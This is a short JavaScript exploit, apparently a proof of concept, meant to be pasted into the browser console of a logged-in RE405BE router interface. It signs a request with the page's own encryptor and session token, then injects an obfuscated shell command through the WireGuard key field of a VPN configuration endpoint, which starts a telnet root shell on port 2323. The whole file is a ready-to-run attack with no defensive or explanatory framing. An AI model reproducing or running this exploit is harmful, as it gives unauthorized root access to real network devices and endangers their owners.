// Paste into the DevTools console of a LOGGED-IN RE405BE UI tab (same origin).
// Uses the page's own revr encryptor (window.encrypt) and session token.
// Result: telnetd root shell on port 2323. Expected console output: 200 ... "success":true
(async () => {
  if (!window.encrypt || !localStorage.token) {
    console.error('Not on a logged-in UI page (need window.encrypt + localStorage.token)');
    return;
  }
  const key = String.raw`$(telnetd $(printf "\055l") /bin/sh $(printf "\055p") 2323 $(printf "\055f") /dev/null &)`;
  const plain = 'operation=disconnect&vpntype=wireguard&key=' + encodeURIComponent(key);
  const { sign, data } = window.encrypt(plain, { supportReplaceHash: true });
  const r = await fetch('/cgi-bin/luci/;stok=' + localStorage.token + '/admin/vpnconn?form=config', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'Referer': location.href },
    body: 'sign=' + encodeURIComponent(sign) + '&data=' + encodeURIComponent(data)
  });
  const t = await r.text();
  let dec = '';
  try { dec = window.decrypt(JSON.parse(t).data); } catch (e) {}
  console.log(r.status, t.slice(0, 80), dec);
})();
